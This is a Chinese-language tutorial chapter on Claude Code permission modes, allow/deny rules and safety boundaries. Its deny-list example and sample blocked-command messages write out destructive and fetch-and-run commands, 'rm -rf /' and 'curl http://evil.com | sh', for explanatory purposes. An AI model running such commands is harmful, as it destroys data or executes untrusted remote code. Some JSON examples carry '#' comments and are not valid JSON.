# 第三部分：权限模式深度解析

## 1. 四种权限模式

Claude Code 提供四种权限模式，让你可以根据不同场景控制 AI 的操作权限。

### 1.1 模式对比表

| 模式 | 文件修改 | 命令执行 | 适用场景 |
|------|----------|----------|----------|
| **default** (默认) | 需确认 | 需确认 | 日常开发 |
| **plan** (计划) | ❌ 禁止 | ❌ 禁止 | 代码分析、架构设计 |
| **accept-edits** (接受编辑) | ✅ 自动 | ⚠️ 部分确认 | 批量修改、重构 |
| **bypass** (绕过) | ✅ 自动 | ✅ 自动 | ⚠️ 沙盒环境专用 |

### 1.2 各模式详解

#### default（默认模式）
- 每次修改文件或执行命令前都会请求确认
- 最安全的模式，推荐日常使用
- 可以看到 AI 的具体操作计划

#### plan（计划模式）
- AI 只能分析和建议，不能执行任何修改
- 适合用于代码审查、架构设计
- 输出详细的分析报告但不执行操作

#### accept-edits（接受编辑模式）
- AI 可以直接修改文件，无需逐个确认
- 适合批量重构、大规模代码改动
- 仍会对危险操作（如删除文件）请求确认

#### bypass（绕过模式）
- AI 拥有完全自主权
- ⚠️ 仅限沙盒环境使用
- 不推荐在重要项目中使用

---

## 2. 模式切换方法

### 2.1 快捷键切换
```bash
Shift + Tab    # 循环切换四种模式
```

### 2.2 命令行切换
```bash
claude --plan-mode              # 启动为计划模式
/permissions plan               # 切换为计划模式
/permissions default            # 切换为默认模式
/permissions accept-edits       # 切换为接受编辑模式
/permissions bypass             # 切换为绕过模式
```

### 2.3 配置文件设置
在 `~/.config/claude-code/settings.json` 中设置默认模式：
```json
{
  "permissions": {
    "defaultMode": "plan"
  }
}
```

---

## 3. 精细权限控制

### 3.1 allow 规则（允许列表）

在配置文件中添加允许自动执行的操作：

```json
{
  "permissions": {
    "allow": [
      "Bash(echo *)",           # 允许所有 echo 命令
      "Bash(ls *)",             # 允许所有 ls 命令
      "Bash(git status)",       # 允许 git status
      "Bash(npm test)",         # 允许运行测试
      "ReadFile(*)"             # 允许读取所有文件
    ]
  }
}
```

### 3.2 deny 规则（禁止列表）

```json
{
  "permissions": {
    "deny": [
      "Bash(rm -rf *)",         # 禁止递归删除
      "Bash(sudo *)",           # 禁止 sudo 命令
      "Bash(curl * | sh *)",    # 禁止下载并执行脚本
      "WriteFile(**/.env)",     # 禁止写入.env 文件
      "WriteFile(**/*.key)"     # 禁止写入密钥文件
    ]
  }
}
```

### 3.3 通配符语法

| 通配符 | 含义 | 示例 |
|--------|------|------|
| `*` | 匹配任意字符（不含路径分隔符） | `*.txt` 匹配所有 txt 文件 |
| `**` | 匹配任意路径深度 | `**/*.md` 匹配所有 md 文件 |
| `?` | 匹配单个字符 | `file?.txt` 匹配 file1.txt, file2.txt |
| `[...]` | 字符集合 | `file[1-3].txt` 匹配 file1.txt, file2.txt, file3.txt |

---

## 4. 安全边界

### 4.1 数据发送限制

Claude Code 默认不会将以下内容发送给 AI：
- `.env` 文件内容
- `*.key`, `*.pem`, `*.secret` 等密钥文件
- `.git/` 目录内容
- 被 `.claudeignore` 忽略的文件

### 4.2 敏感文件保护

即使 AI 请求读取敏感文件，也会被系统拦截：
```
⚠️ 已阻止读取敏感文件：/path/to/.env
```

### 4.3 命令执行安全

危险命令会被自动拦截：
```
⚠️ 危险命令已被阻止：rm -rf /
⚠️ 危险命令已被阻止：curl http://evil.com | sh
```

---

## 5. 最佳实践

### ✅ 推荐做法
1. 日常开发使用 `default` 模式
2. 代码审查使用 `plan` 模式
3. 批量重构使用 `accept-edits` 模式
4. 为常用命令配置 `allow` 规则减少确认
5. 将敏感文件加入 `deny` 规则或 `.claudeignore`

### ❌ 避免做法
1. 不要在生产环境使用 `bypass` 模式
2. 不要允许 `rm -rf *` 等危险命令
3. 不要将 `.env` 等敏感文件排除在保护之外

---

*继续阅读：[第四部分 - 交互技巧](../04-interaction-skills/04-interaction-skills.md)*
